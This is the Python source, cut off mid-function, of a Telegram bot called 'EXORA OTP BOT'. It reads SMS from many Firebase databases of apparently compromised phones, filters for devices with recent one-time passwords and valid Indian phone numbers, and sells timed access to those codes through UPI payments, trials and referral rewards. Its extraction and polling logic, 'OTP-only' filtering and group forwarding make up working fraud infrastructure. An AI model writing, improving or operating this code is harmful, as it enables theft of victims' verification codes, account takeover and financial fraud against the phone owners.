
#!/usr/bin/env python3
"""
EXORA OTP BOT — ROYAL GOLD FINAL
- Sequential message flow (no edit/delete)
- Strict Force Join + Captcha
- Only OTP-active devices with valid phone number
- Device UI (ERA style) + Royal Gold theme
- 15 min trial, 30 min/refer, 10 min session rule
- Hours-based packages, UPI QR + Admin Approve/Reject
- OTP-only alert filter + OTP group forward
"""

import os
import re
import json
import time
import asyncio
import logging
import gc
import random
from html import escape as html_escape
from collections import Counter
from datetime import datetime
from typing import Optional, Dict, List, Tuple, Set

import aiohttp
from telegram import (
    Bot, Update, InlineKeyboardButton, InlineKeyboardMarkup,
)
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    MessageHandler, filters, ContextTypes,
)

# ============================================================
# CONFIG
# ============================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "PUT_YOUR_BOT_TOKEN_HERE").strip()
ADMIN_IDS = [int(x) for x in os.getenv("ADMIN_IDS", "8609011345,9101791807").split(",") if x.strip()]
BOT_USERNAME = os.getenv("BOT_USERNAME", "ExoraOtpBot").strip()

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(name)s | %(message)s",
)
logger = logging.getLogger("ExoraRoyalBot")

# ============================================================
# CONSTANTS
# ============================================================
FB_REQUEST_TIMEOUT = 10
FB_RETRY_MAX = 1
FB_RETRY_BACKOFF = 1.2
FB_CLIENTS_MAX_BYTES = 50 * 1024 * 1024
FB_MESSAGES_LIMIT = 5
MAX_FIREBASES = 40
CLEANUP_INTERVAL = 60
SMS_MONITOR_INTERVAL = 1
SMS_MONITOR_DURATION = 600
SMS_MONITOR_IDLE_TIMEOUT = 600          # 10 min session rule / idle
OTP_ACTIVE_WINDOW_SEC = 7 * 24 * 3600   # last 7 days OTP activity

NEW_USER_TRIAL_MINUTES = 15
NEW_USER_TRIAL_SECONDS = NEW_USER_TRIAL_MINUTES * 60
REFERRAL_MINUTES = 30
REFERRAL_SECONDS = REFERRAL_MINUTES * 60
GIFT_ACCESS_MAX_HOURS = 24 * 365

DEFAULT_PACKAGES = {
    "2h": {"hours": 2, "price": 40,  "label": "2 Hours"},
    "4h": {"hours": 4, "price": 85,  "label": "4 Hours"},
    "5h": {"hours": 5, "price": 110, "label": "5 Hours"},
}

FORCE_JOIN_FILE = os.getenv("FORCE_JOIN_FILE", "force_join_channels.json")
USER_IDS_FILE = os.getenv("USER_IDS_FILE", "bot_users.json")
MAINTENANCE_FILE = os.getenv("MAINTENANCE_FILE", "maintenance_mode.json")
GLOBAL_FB_FILE = os.getenv("GLOBAL_FB_FILE", "global_firebases.json")
GLOBAL_DEVICE_CACHE_FILE = os.getenv("GLOBAL_DEVICE_CACHE_FILE", "global_devices_cache.json")
CAPTCHA_STATE_FILE = os.getenv("CAPTCHA_STATE_FILE", "captcha_state.json")
REFERRAL_DB_FILE = os.getenv("REFERRAL_DB_FILE", "referrals.json")
SETTINGS_FILE = os.getenv("SETTINGS_FILE", "bot_settings.json")
PAYMENTS_FILE = os.getenv("PAYMENTS_FILE", "payments.json")

ACCESS_CHECK_INTERVAL = 30
ADMIN_DEVICE_REFRESH_INTERVAL = 180

DEFAULT_CHANNELS = [
    {"id": "@EXORxPANEL", "label": "@EXORxPANEL", "url": "https://t.me/EXOR_PANEL"},
]

_PHONE_PATTERNS = [
    re.compile(r'\b(?:\+91|91|0)?([6-9]\d{9})\b'),
    re.compile(r'[^0-9]([6-9]\d{9})[^0-9]'),
    re.compile(r'(\+91[-\s]?[6-9][0-9]{9})'),
]
_PHONE_RE = re.compile(r'(?:\+?91[-\s]?|0)?([6-9]\d{9})')

# ============================================================
# JSON HELPERS
# ============================================================
def _load_json(path, default):
    try:
        with open(path, "r", encoding="utf-8") as fh:
            return json.load(fh)
    except Exception:
        return default


def _save_json(path, data):
    try:
        tmp = f"{path}.tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(data, fh, ensure_ascii=False, indent=2)
        os.replace(tmp, path)
    except OSError as exc:
        logger.warning("save error %s: %s", path, exc)


def _load_required_channels():
    saved = _load_json(FORCE_JOIN_FILE, None)
    if isinstance(saved, list):
        out = [c for c in saved if isinstance(c, dict) and c.get("id")]
        if out:
            return out
    return list(DEFAULT_CHANNELS)


def _save_required_channels():
    _save_json(FORCE_JOIN_FILE, REQUIRED_CHANNELS)


def _load_user_ids():
    vals = _load_json(USER_IDS_FILE, [])
    try:
        return {int(v) for v in vals}
    except Exception:
        return set()


def _save_user_ids():
    _save_json(USER_IDS_FILE, sorted(known_users))


def _load_bool(path, default=False):
    saved = _load_json(path, None)
    if isinstance(saved, dict):
        return bool(saved.get("enabled", default))
    if isinstance(saved, bool):
        return saved
    return default


def _save_bool(path, value):
    _save_json(path, {"enabled": bool(value)})


def _load_global_firebases():
    saved = _load_json(GLOBAL_FB_FILE, [])
    if not isinstance(saved, list):
        return []
    out = []
    for i, item in enumerate(saved):
        if isinstance(item, dict) and item.get("url"):
            u = str(item["url"]).strip().rstrip("/")
            while u.endswith(".json"):
                u = u[:-5].rstrip("/")
            if "firebaseio.com" in u or "firebasedatabase.app" in u:
                out.append((u, str(item.get("tag") or f"FB{i+1}")))
    return out


def _save_global_firebases():
    _save_json(GLOBAL_FB_FILE, [{"url": u, "tag": t} for u, t in global_fb_list])


def _retag_global_firebases():
    global global_fb_list
    global_fb_list = [(u, f"FB{i+1}") for i, (u, _) in enumerate(global_fb_list)]


def _load_settings() -> Dict:
    data = _load_json(SETTINGS_FILE, {})
    if not isinstance(data, dict):
        data = {}
    data.setdefault("upi_id", "")
    data.setdefault("qr_file_id", "")
    data.setdefault("otp_group_id", "")
    data.setdefault("support_username", "ExoraSupport")
    pkgs = data.get("packages")
    valid = False
    if isinstance(pkgs, dict) and pkgs:
        valid = all(isinstance(p, dict) and "hours" in p for p in pkgs.values())
    if not valid:
        data["packages"] = dict(DEFAULT_PACKAGES)
    return data


def _save_settings():
    _save_json(SETTINGS_FILE, BOT_SETTINGS)


def _load_global_device_cache():
    saved = _load_json(GLOBAL_DEVICE_CACHE_FILE, {})
    if not isinstance(saved, dict) or not isinstance(saved.get("devices"), dict):
        return {"devices": {}, "online_count": 0, "offline_count": 0,
                "per_fb": {}, "updated_at": ""}
    saved.setdefault("per_fb", {})
    return saved


def _save_global_device_cache(cache):
    _save_json(GLOBAL_DEVICE_CACHE_FILE, cache)


# ============================================================
# GLOBAL STATE
# ============================================================
REQUIRED_CHANNELS = _load_required_channels()
maintenance_mode = _load_bool(MAINTENANCE_FILE, False)
captcha_enabled = _load_bool(CAPTCHA_STATE_FILE, True)
global_fb_list = _load_global_firebases()
BOT_SETTINGS = _load_settings()
global_device_cache = _load_global_device_cache()
PAYMENTS_DB = _load_json(PAYMENTS_FILE, {})
if not isinstance(PAYMENTS_DB, dict):
    PAYMENTS_DB = {}

_last_refresh_time = time.monotonic()
known_users = _load_user_ids()
user_access_state: Dict[int, bool] = {}
verified_access_users: Set[int] = set()
_referral_lock = asyncio.Lock()

REFERRAL_DB: Dict[str, dict] = _load_json(REFERRAL_DB_FILE, {})
if not isinstance(REFERRAL_DB, dict):
    REFERRAL_DB = {}


def _save_referral_db():
    _save_json(REFERRAL_DB_FILE, REFERRAL_DB)


def _save_payments_db():
    _save_json(PAYMENTS_FILE, PAYMENTS_DB)


# ============================================================
# PHONE VALIDATION
# ============================================================
def _is_valid_phone(phone) -> bool:
    if phone is None:
        return False
    s = str(phone).strip()
    if not s or s.lower() in ("—", "-", "n/a", "na", "none", "null", "unknown", "undefined"):
        return False
    m = _PHONE_RE.search(s)
    if not m:
        return False
    return bool(re.fullmatch(r"[6-9]\d{9}", m.group(1)))


# ============================================================
# REFERRAL / ACCESS
# ============================================================
def _ensure_user_record(user_id: int) -> dict:
    uid = str(user_id)
    if uid not in REFERRAL_DB:
        REFERRAL_DB[uid] = {
            "access_expires_at": 0.0,
            "referrals": [],
            "referred_by": None,
            "referral_count": 0,
            "expired_notified": False,
            "captcha_verified": False,
            "new_trial_used": False,
        }
    else:
        rec = REFERRAL_DB[uid]
        rec.setdefault("access_expires_at", 0.0)
        rec.setdefault("referrals", [])
        rec.setdefault("referred_by", None)
        rec.setdefault("referral_count", len(rec.get("referrals", [])))
        rec.setdefault("expired_notified", False)
        rec.setdefault("captcha_verified", False)
        rec.setdefault("new_trial_used", False)
    return REFERRAL_DB[uid]


def get_remaining_seconds(user_id: int) -> float:
    if user_id in ADMIN_IDS:
        return float("inf")
    rec = _ensure_user_record(user_id)
    return max(0.0, rec.get("access_expires_at", 0.0) - time.time())


def has_access(user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    return get_remaining_seconds(user_id) > 0


def format_remaining_time_short(seconds: float) -> str:
    if seconds == float("inf"):
        return "Unlimited ♾️"
    if seconds <= 0:
        return "⏳ 𝐄𝐗𝐏𝐈𝐑𝐄𝐃"
    total_sec = int(seconds)
    m = total_sec // 60
    s = total_sec % 60
    h = m // 60
    m = m % 60
    if h > 0:
        return f"{h}h {m}m"
    if m > 0:
        return f"{m}m {s}s" if s else f"{m}m"
    return f"{s}s"


def format_remaining_time(user_id: int) -> str:
    if user_id in ADMIN_IDS:
        return "Unlimited ♾️"
    sec = get_remaining_seconds(user_id)
    if sec <= 0:
        return "⏳ 𝐄𝐗𝐏𝐈𝐑𝐄𝐃"
    return format_remaining_time_short(sec)


def grant_access(user_id: int, seconds: int):
    rec = _ensure_user_record(user_id)
    now = time.time()
    cur = rec.get("access_expires_at", 0.0)
    rec["access_expires_at"] = (now if cur < now else cur) + seconds
    rec["expired_notified"] = False
    _save_referral_db()


def revoke_access(user_id: int):
    rec = _ensure_user_record(user_id)
    rec["access_expires_at"] = 0.0
    rec["expired_notified"] = False
    _save_referral_db()


def claim_new_user_trial(user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return False
    rec = _ensure_user_record(user_id)
    if rec.get("new_trial_used"):
        return False
    rec["new_trial_used"] = True
    grant_access(user_id, NEW_USER_TRIAL_SECONDS)
    return True


async def process_referral(referrer_id: int, referred_id: int) -> dict:
    async with _referral_lock:
        if referrer_id == referred_id:
            return {"success": False, "reason": "self"}
        if referrer_id in ADMIN_IDS:
            return {"success": False, "reason": "admin"}
        if str(referrer_id) not in REFERRAL_DB:
            return {"success": False, "reason": "invalid"}
        ref_rec = _ensure_user_record(referrer_id)
        new_rec = _ensure_user_record(referred_id)
        if new_rec.get("referred_by") is not None:
            return {"success": False, "reason": "already"}
        if referred_id in ref_rec.get("referrals", []):
            return {"success": False, "reason": "dup"}
        now = time.time()
        cur = ref_rec.get("access_expires_at", 0.0)
        ref_rec["access_expires_at"] = (now if cur < now else cur) + REFERRAL_SECONDS
        ref_rec["expired_notified"] = False
        ref_rec.setdefault("referrals", []).append(referred_id)
        ref_rec["referral_count"] = len(ref_rec["referrals"])
        new_rec["referred_by"] = referrer_id
        _save_referral_db()
        return {
            "success": True,
            "reason": "ok",
            "referrer_remaining": format_remaining_time_short(get_remaining_seconds(referrer_id)),
        }


# ============================================================
# FIREBASE HELPERS
# ============================================================
def normalize_fb_url(url: str) -> Optional[str]:
    try:
        if not url or not isinstance(url, str):
            return None
        u = url.strip()
        if not u.startswith("http"):
            return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u:
            return None
        u = u.rstrip("/")
        while u.endswith(".json"):
            u = u[:-5].rstrip("/")
        return u
    except Exception:
        return None


def build_fb_endpoint(base_url: str, path: str = "", query: str = "") -> str:
    base = base_url.rstrip("/")
    p = (path or "").strip("/")
    q = (query or "").strip().lstrip("?")
    url = f"{base}/{p}/.json" if p else f"{base}/.json"
    if q:
        url += f"?{q}"
    return url


async def fb_get_json(session, url, *, timeout=FB_REQUEST_TIMEOUT,
                      max_bytes=FB_CLIENTS_MAX_BYTES, retries=FB_RETRY_MAX):
    last_err = ""
    for attempt in range(retries + 1):
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as resp:
                status = resp.status
                if status == 413:
                    return None, "TOO_LARGE", "413"
                cl = resp.headers.get("Content-Length")
                if cl and cl.isdigit() and int(cl) > max_bytes:
                    return None, "TOO_LARGE", f"CL {cl}"
                body = b""
                async for chunk in resp.content.iter_chunked(8192):
                    body += chunk
                    if len(body) > max_bytes:
                        return None, "TOO_LARGE", "too big"
                text = body.decode("utf-8", errors="ignore").strip()
                if status in (401, 403):
                    return None, "ACCESS_DENIED", f"HTTP {status}"
                if status == 404:
                    return None, "NOT_FOUND", "HTTP 404"
                if status >= 400:
                    return None, "HTTP_ERROR", f"HTTP {status}"
                if not text or text == "null":
                    return None, "EMPTY_DATA", "null"
                try:
                    data = json.loads(text)
                except json.JSONDecodeError:
                    return None, "INVALID_JSON", "decode"
                if data is None:
                    return None, "EMPTY_DATA", "null"
                return data, "SUCCESS", ""
        except asyncio.TimeoutError:
            last_err = "timeout"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "TIMEOUT", last_err
        except aiohttp.ClientError as e:
            last_err = type(e).__name__
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "CONNECTION_ERROR", last_err
        except Exception as e:
            return None, "OTHER_ERROR", str(e)[:80]
    return None, "OTHER_ERROR", last_err


def _is_online(info) -> bool:
    if not isinstance(info, dict):
        return False
    for k in ("status", "online", "isOnline", "is_online", "active",
              "isActive", "state", "connection"):
        v = info.get(k)
        if isinstance(v, bool):
            return v
        if isinstance(v, (int, float)):
            return int(v) == 1
        if isinstance(v, str):
            s = v.strip().lower()
            if s in ("true", "1", "online", "active", "on", "connected", "yes"):
                return True
            if s in ("false", "0", "offline", "inactive", "off", "disconnected", "no", "dead"):
                return False
    now = time.time()
    for tk in ("lastSeen", "lastActive", "lastPing", "lastUpdate",
               "timestamp", "time", "lastOnline"):
        v = info.get(tk)
        if v is not None:
            try:
                n = float(str(v))
                if n > 1e12:
                    n /= 1000
                if n > 1e9 and (now - n) < 900:
                    return True
            except Exception:
                pass
    return False


def _get_device_name(info, cid):
    if not isinstance(info, dict):
        return cid
    for key in ("modelName", "model", "deviceName", "name"):
        v = info.get(key)
        if v and str(v).strip() and str(v) != "-":
            return str(v).strip()
    return cid


def _find_phone_deep(obj) -> str:
    if obj is None:
        return ""
    if isinstance(obj, (int, float)):
        s = str(int(obj))
        m = _PHONE_RE.search(s)
        return m.group(1) if m else ""
    if isinstance(obj, str):
        m = _PHONE_RE.search(obj)
        return m.group(1) if m else ""
    if isinstance(obj, dict):
        for k in ("mobNo", "mob_no", "mobile", "mobileNo", "phone", "phoneNumber",
                  "phone_number", "number", "simNo", "sim_number", "msisdn",
                  "sender", "address"):
            if k in obj:
                p = _find_phone_deep(obj.get(k))
                if p:
                    return p
        for v in obj.values():
            p = _find_phone_deep(v)
            if p:
                return p
    if isinstance(obj, (list, tuple)):
        for v in obj:
            p = _find_phone_deep(v)
            if p:
                return p
    return ""


def _get_mob_no(info):
    return _find_phone_deep(info)


def _get_raw_attr(info: dict, keys: Tuple[str, ...]) -> str:
    if not isinstance(info, dict):
        return "—"
    for k in keys:
        v = info.get(k)
        if v is not None and str(v).strip() and str(v).strip() != "-":
            return str(v).strip()
    for v in info.values():
        if isinstance(v, dict):
            for k in keys:
                vv = v.get(k)
                if vv is not None and str(vv).strip() and str(vv).strip() != "-":
                    return str(vv).strip()
    return "—"


def _newest_messages(msgs, limit=FB_MESSAGES_LIMIT):
    if not isinstance(msgs, dict):
        return []
    try:
        keys = sorted(msgs.keys(), key=lambda x: int(x), reverse=True)
    except (TypeError, ValueError):
        keys = list(msgs.keys())[::-1]
    return [msgs[k] for k in keys[:limit] if isinstance(msgs.get(k), dict)]


def _newest_with_keys(msgs, limit=FB_MESSAGES_LIMIT):
    if isinstance(msgs, list):
        out = []
        for i, value in list(enumerate(msgs))[-limit:][::-1]:
            if isinstance(value, dict):
                out.append((str(i), value))
        return out
    if not isinstance(msgs, dict):
        return []

    def _sort_token(k):
        s = str(k)
        try:
            return (0, int(s), "")
        except (TypeError, ValueError):
            return (1, 0, s)

    keys = sorted(msgs.keys(), key=_sort_token, reverse=True)
    out = []
    for k in keys[:limit]:
        v = msgs.get(k)
        if isinstance(v, dict):
            out.append((str(k), v))
    return out


def _extract_msg_body(m: dict) -> str:
    if not isinstance(m, dict):
        return ""
    for key in ("body", "message", "msg", "text", "content",
                "sms", "smsBody", "messageBody", "SMS", "msgBody"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return ""


def _extract_msg_sender(m: dict) -> str:
    if not isinstance(m, dict):
        return "Unknown"
    for key in ("sender", "from", "address", "number", "phone",
                "phoneNumber", "mobile", "mobNo", "src", "originator",
                "senderNumber", "fromNumber"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return "Unknown"


def _format_time(ts_key) -> str:
    if not ts_key:
        return "Unknown"
    try:
        s = str(ts_key).strip()
        if re.fullmatch(r'\d+', s):
            n = int(s)
            if n > 10**12:
                n = n // 1000
            elif n < 10**9:
                return s
            dt = datetime.fromtimestamp(n)
            return dt.strftime("%d-%m-%Y | %I:%M:%S %p")
        return s
    except Exception:
        return str(ts_key)


def _extract_msg_time(m: dict, fallback_key: str = "") -> str:
    if isinstance(m, dict):
        for key in ("time", "timestamp", "date", "receivedTime", "received_at",
                    "sentTime", "dateTime", "createdAt"):
            v = m.get(key)
            if v is not None and str(v).strip():
                return _format_time(v)
    if fallback_key:
        return _format_time(fallback_key)
    return "Unknown"


# ============================================================
# STRICT OTP EXTRACTION (NO N/A, NO CASHBACK FALSE POSITIVE)
# ============================================================
def _extract_otp(body: str) -> Optional[str]:
    if not body:
        return None
    text = str(body).replace("\u200b", " ").replace("\u00a0", " ")
    # URL, currency, account number remove
    clean = re.sub(r'(?:https?://|www\.|bit\.ly/)\S+', ' ', text, flags=re.I)
    clean = re.sub(r'(?:rs\.?|inr|₹)\s*\d+(?:\.\d+)?', ' ', clean, flags=re.I)
    clean = re.sub(r'\ba/?c\s*[\(:]?\s*\d+\b', ' ', clean, flags=re.I)

    kw = (
        r'(?:otp|o\.t\.p|one[\s\-]?time(?:\s+(?:password|code|pin))?|'
        r'verification(?:\s+code)?|verify|passcode|login\s*(?:code|otp)?|'
        r'security\s+code|auth(?:entication)?\s+code|confirmation\s+code|'
        r'\bcode\b)'
    )
    m = re.search(rf'{kw}\D{{0,40}}?(\d{{4,8}})\b', clean, re.IGNORECASE)
    if m:
        c = m.group(1)
        if c and c.isdigit() and 4 <= len(c) <= 8:
            return c
    m = re.search(rf'\b(\d{{4,8}})\b\D{{0,40}}?{kw}', clean, re.IGNORECASE)
    if m:
        c = m.group(1)
        if c and c.isdigit() and 4 <= len(c) <= 8:
            return c
    return None


def extract_phone_from_messages(msgs) -> Optional[str]:
    try:
        if not isinstance(msgs, dict):
            return None
        counts = Counter()
        for m in _newest_messages(msgs, limit=15):
            if not isinstance(m, dict):
                continue
            text = _extract_msg_body(m)
            for pat in _PHONE_PATTERNS:
                for num in pat.findall(text):
                    d = re.sub(r'\D', '', num)
                    if len(d) == 10 and d[0] in '6789':
                        counts[d] += 1
                    elif len(d) == 12 and d.startswith('91') and d[2] in '6789':
                        counts[d[2:]] += 1
        return counts.most_common(1)[0][0] if counts else None
    except Exception:
        return None


# ============================================================
# FIREBASE FETCH (STRICT OTP-ACTIVE + VALID PHONE ONLY)
# ============================================================
async def _try_fetch_clients(session, fb_url: str):
    data, status, _ = await fb_get_json(session, build_fb_endpoint(fb_url, ""))
    if status == "SUCCESS" and isinstance(data, dict):
        clients = None
        if isinstance(data.get("clients"), dict):
            clients = data["clients"]
        elif isinstance(data.get("devices"), dict):
            clients = data["devices"]
        messages = data.get("messages") if isinstance(data.get("messages"), dict) else {}
        if isinstance(clients, dict) and clients:
            return clients, messages
    (cdata, cst, _), (ddata, dst, _) = await asyncio.gather(
        fb_get_json(session, build_fb_endpoint(fb_url, "clients"),
                    max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
        fb_get_json(session, build_fb_endpoint(fb_url, "devices"),
                    max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
    )
    if cst == "SUCCESS" and isinstance(cdata, dict) and cdata:
        return cdata, {}
    if dst == "SUCCESS" and isinstance(ddata, dict) and ddata:
        return ddata, {}
    return {}, {}


async def _fetch_phone_lookup(session, fb_url: str, cid: str):
    try:
        murl = build_fb_endpoint(fb_url, f"messages/{cid}",
                                 query='orderBy="$key"&limitToLast=15')
        fetched, status, _ = await fb_get_json(
            session, murl, max_bytes=FB_CLIENTS_MAX_BYTES,
            timeout=min(FB_REQUEST_TIMEOUT, 4), retries=0)
        if status == "SUCCESS" and isinstance(fetched, dict):
            return cid, extract_phone_from_messages(fetched)
    except Exception:
        pass
    return cid, None


def _has_recent_otp_activity(messages_node, cid: str) -> bool:
    """Sirf tab True jab device ke recent message me actual OTP mile."""
    if not isinstance(messages_node, dict):
        return False
    m_data = messages_node.get(cid) or messages_node.get(str(cid))
    if not isinstance(m_data, dict) or not m_data:
        return False
    pairs = _newest_with_keys(m_data, limit=10)
    now = time.time()
    for ts_key, m in pairs:
        body = _extract_msg_body(m)
        if not _extract_otp(body):
            continue
        ts_val = None
        if isinstance(m, dict):
            for k in ("time", "timestamp", "receivedTime", "sentTime",
                      "dateTime", "createdAt", "date"):
                v = m.get(k)
                if v is not None and str(v).strip():
                    ts_val = str(v).strip()
                    break
        if not ts_val and ts_key:
            ts_val = str(ts_key)
        if ts_val and re.fullmatch(r"\d+", ts_val):
            try:
                n = int(ts_val)
                if n > 1e12:
                    n /= 1000
                if n > 1e9 and (now - n) > OTP_ACTIVE_WINDOW_SEC:
                    continue
            except Exception:
                pass
        return True
    return False


async def fetch_devices_from_one(fb_url: str, fb_tag: str,
                                 only_online: bool = True,
                                 only_otp_active: bool = True,
                                 prefetched=None) -> Dict[str, dict]:
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    result = {}
    try:
        clients, messages_node = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return {}

        # Agar fallback /clients se aaya aur messages_node empty hai, root messages try karo
        if not messages_node:
            mdata, mst, _ = await fb_get_json(
                session, build_fb_endpoint(fb_url, "messages"),
                max_bytes=FB_CLIENTS_MAX_BYTES, retries=0)
            if mst == "SUCCESS" and isinstance(mdata, dict):
                messages_node = mdata

        phone_lookups = {}
        lookup_ids = [
            str(cid) for cid, info in clients.items()
            if isinstance(info, dict)
            and (not only_online or _is_online(info))
            and not _get_mob_no(info)
            and not isinstance(messages_node.get(cid), dict)
        ][:50]
        if lookup_ids:
            lookup_results = await asyncio.gather(*[
                _fetch_phone_lookup(session, fb_url, cid) for cid in lookup_ids
            ], return_exceptions=True)
            phone_lookups = {
                cid: phone for result in lookup_results
                if isinstance(result, tuple)
                for cid, phone in [result]
                if phone
            }

        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                cid_s = str(cid).strip()
                if not cid_s or cid_s.lower() in ("null", "undefined", "none"):
                    continue
                is_online = _is_online(info)
                if only_online and not is_online:
                    continue
                if not only_online and is_online:
                    continue

                # STRICT: sirf actual OTP wale devices
                if only_otp_active:
                    if not _has_recent_otp_activity(messages_node, cid_s):
                        continue

                phone = _get_mob_no(info)
                if not phone:
                    m_data = messages_node.get(cid) if isinstance(messages_node, dict) else None
                    if not isinstance(m_data, dict):
                        ext = phone_lookups.get(str(cid))
                        if ext:
                            phone = ext
                    if isinstance(m_data, dict) and m_data:
                        ext = extract_phone_from_messages(m_data)
                        if ext:
                            phone = ext
                # STRICT: valid 10-digit number hi accept karo, CID hash reject
                if not _is_valid_phone(phone):
                    continue
                prefixed_id = f"{fb_tag}|{cid_s}"
                result[prefixed_id] = {
                    "name": _get_device_name(info, cid_s),
                    "phone": phone,
                    "raw": info,
                    "online": is_online,
                    "fb_url": fb_url,
                    "fb_tag": fb_tag,
                    "real_cid": cid_s,
                }
            except Exception:
                continue
        return result
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_from_one(fb_url: str, fb_tag: str, prefetched=None) -> Tuple[int, int]:
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    online = 0
    offline = 0
    try:
        clients, _ = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return 0, 0
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                if _is_online(info):
                    online += 1
                else:
                    offline += 1
            except Exception:
                continue
        return online, offline
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_all_firebases(fb_list: List[tuple], prefetched=None):
    prefetched = prefetched or {}
    tasks = [fetch_counts_from_one(url, tag, prefetched=prefetched.get(url))
             for url, tag in fb_list]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    total_online = 0
    total_offline = 0
    per_fb: Dict[str, dict] = {}
    for (url, tag), r in zip(fb_list, results):
        if isinstance(r, Exception) or not r:
            per_fb[tag] = {"online": 0, "offline": 0}
            continue
        per_fb[tag] = {"online": r[0], "offline": r[1]}
        total_online += r[0]
        total_offline += r[1]
    return total_online, total_offline, per_fb


async def fetch_devices_all_firebases(fb_list: List[tuple],
                                       only_online: bool = True,
                                       only_otp_active: bool = True,
                                       max_per_fb: int = 100,
                                       prefetched=None) -> Dict[str, dict]:
    prefetched = prefetched or {}
    tasks = [fetch_devices_from_one(url, tag, only_online,
                                     only_otp_active=only_otp_active,
                                     prefetched=prefetched.get(url))
             for url, tag in fb_list]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    merged = {}
    seen_phones = set()
    seen_cids = set()
    for r in results:
        if isinstance(r, Exception) or not r:
            continue
        for k, v in list(r.items())[:max_per_fb]:
            phone = str(v.get("phone") or "").strip()
            real_cid = str(v.get("real_cid") or "").strip()
            if not _is_valid_phone(phone):
                continue
            if phone in seen_phones or real_cid in seen_cids:
                continue
            seen_phones.add(phone)
            seen_cids.add(real_cid)
            merged[k] = v
    return merged


async def refresh_global_device_cache():
    global global_device_cache, _last_refresh_time
    if not global_fb_list:
        global_device_cache = {
            "devices": {}, "online_count": 0, "offline_count": 0,
            "per_fb": {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
        return global_device_cache
    try:
        devices = await fetch_devices_all_firebases(
            global_fb_list, only_online=True, only_otp_active=True, max_per_fb=150)
        devices = devices or {}
        per_fb: Dict[str, dict] = {}
        for url, tag in global_fb_list:
            per_fb[tag] = {"online": 0, "offline": 0}
        for k, v in devices.items():
            tag = str(v.get("fb_tag") or "?")
            per_fb.setdefault(tag, {"online": 0, "offline": 0})
            per_fb[tag]["online"] += 1
        global_device_cache = {
            "devices": devices,
            "online_count": len(devices),
            "offline_count": 0,
            "per_fb": per_fb,
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
    except Exception as exc:
        logger.error("refresh cache: %s", exc)
    return global_device_cache


async def _global_device_refresh_loop():
    while True:
        try:
            await refresh_global_device_cache()
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.error("refresh loop: %s", exc)
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)


async def fetch_last_sms(fb_url: str, device_id: str, limit: int = FB_MESSAGES_LIMIT):
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        url = build_fb_endpoint(fb_url, f"messages/{device_id}",
                                query=f'orderBy="$key"&limitToLast={limit}')
        data, status, _ = await fb_get_json(session, url)
        if status == "SUCCESS" and isinstance(data, (dict, list)):
            return _newest_with_keys(data, limit=limit)
        url = build_fb_endpoint(fb_url, f"messages/{device_id}")
        data, status, _ = await fb_get_json(session, url)
        if status != "SUCCESS" or not isinstance(data, (dict, list)):
            return []
        return _newest_with_keys(data, limit=limit)
    finally:
        try:
            await session.close()
        except Exception:
            pass


# ============================================================
# ROYAL GOLD STYLING
# ============================================================
def _bold(text: str) -> str:
    out = []
    for ch in str(text):
        if "A" <= ch <= "Z":
            out.append(chr(0x1D5D4 + (ord(ch) - ord("A"))))
        elif "a" <= ch <= "z":
            out.append(chr(0x1D5EE + (ord(ch) - ord("a"))))
        elif "0" <= ch <= "9":
            out.append(chr(0x1D7EC + (ord(ch) - ord("0"))))
        else:
            out.append(ch)
    return "".join(out)


def _gold_line() -> str:
    return "━━━━━━━━━━━━━━━━━━━━━"


def _bold_blockquote(text: str) -> str:
    if str(text).lstrip().startswith("<blockquote>"):
        return str(text)
    raw = str(text)

    def convert_plain(value: str) -> str:
        return html_escape(_bold(value.replace("*", "")), quote=False)

    pieces = []
    cursor = 0
    pattern = re.compile(
        r"(?P<html_code><code>(?P<html_inner>.*?)</code>)|(?P<bt>`(?P<bt_inner>[^`]+)`)",
        re.DOTALL | re.IGNORECASE,
    )
    for match in pattern.finditer(raw):
        pieces.append(convert_plain(raw[cursor:match.start()]))
        if match.group("html_code"):
            pieces.append(f"<code>{html_escape(match.group('html_inner'), quote=False)}</code>")
        else:
            pieces.append(f"<code>{html_escape(match.group('bt_inner'), quote=False)}</code>")
        cursor = match.end()
    pieces.append(convert_plain(raw[cursor:]))
    return f"<blockquote>{''.join(pieces)}</blockquote>"


def styled_button(text: str, callback_data: str, style: str = "primary"):
    kwargs = {"callback_data": callback_data}
    if style:
        kwargs["api_kwargs"] = {"style": style}
    try:
        return InlineKeyboardButton(_bold(text), **kwargs)
    except TypeError:
